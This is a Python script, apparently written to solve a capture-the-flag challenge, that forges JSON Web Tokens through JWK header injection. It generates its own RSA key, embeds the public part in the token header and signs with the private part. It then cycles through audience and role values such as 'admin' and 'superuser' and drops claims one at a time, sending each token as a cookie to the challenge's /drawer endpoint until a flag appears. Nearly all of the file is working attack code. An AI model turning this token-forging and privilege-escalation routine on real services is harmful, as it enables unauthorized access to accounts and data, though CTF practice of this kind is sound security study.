#!/usr/bin/env python3
"""Forge JWTs with jwk-injection. Try varying aud, role, iss, etc."""
import base64, json, subprocess, sys, itertools

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-f50b12dac0fe793c.tjc.tf'

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes, serialization

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()

jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

def sign_rs256(header, payload):
    h_b64 = b64url(header); p_b64 = b64url(payload)
    msg = f'{h_b64}.{p_b64}'.encode()
    sig = priv.sign(msg, padding.PKCS1v15(), hashes.SHA256())
    s_b64 = base64.urlsafe_b64encode(sig).rstrip(b'=').decode()
    return f'{h_b64}.{p_b64}.{s_b64}'

def test(token, label):
    r = subprocess.run(['curl','-sL', f'{URL}/drawer','-A','Mozilla/5.0',
                        '-b', f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    body = r.stdout
    if 'tjctf{' in body:
        print(f'  *** {label}: FLAG ***')
        print(body[body.find('panel'):body.find('panel')+2000])
        return True
    if 'rejected that badge' in body: m='REJ'
    elif 'drawer stays shut' in body: m='ROLE_WRONG'
    elif 'badge is required' in body: m='NO_BADGE'
    else:
        # might be success
        m = body[:300]
    return m

base = {
    "iss":"paper-trail-office","aud":"paper-trail-visitors",
    "sub":"67181ec5e2442dee","name":"Alex","role":"visitor",
    "iat":1779007434,"nbf":1779007434,"exp":1799999999
}

# Vary aud and role
auds = ['paper-trail-visitors','paper-trail-staff','paper-trail-admins','paper-trail-clerks',
        'paper-trail-office','paper-trail-vault','paper-trail-keepers','paper-trail-officers',
        'paper-trail-supervisors','paper-trail-admin','paper-trail-vip','paper-trail-management']
roles = ['admin','staff','clerk','auditor','manager','keeper','vault','officer','supervisor','superuser']

print('=== Varying aud + role ===')
for aud, role in itertools.product(auds, roles):
    p = dict(base); p['aud']=aud; p['role']=role
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    token = sign_rs256(h, p)
    res = test(token, f'aud={aud} role={role}')
    if res is True: sys.exit(0)
    if res not in ('REJ','ROLE_WRONG','NO_BADGE'):
        print(f'  ! aud={aud} role={role}: NEW_RESPONSE: {res[:300]}')

print('\n=== Try removing fields ===')
for omit_field in ['role','aud','iss','sub','name','iat','nbf','exp']:
    p = dict(base); p['role']='admin'; del p[omit_field]
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    token = sign_rs256(h, p)
    res = test(token, f'omit {omit_field}')
    print(f'  omit {omit_field}: {res if isinstance(res,str) else "?"}')
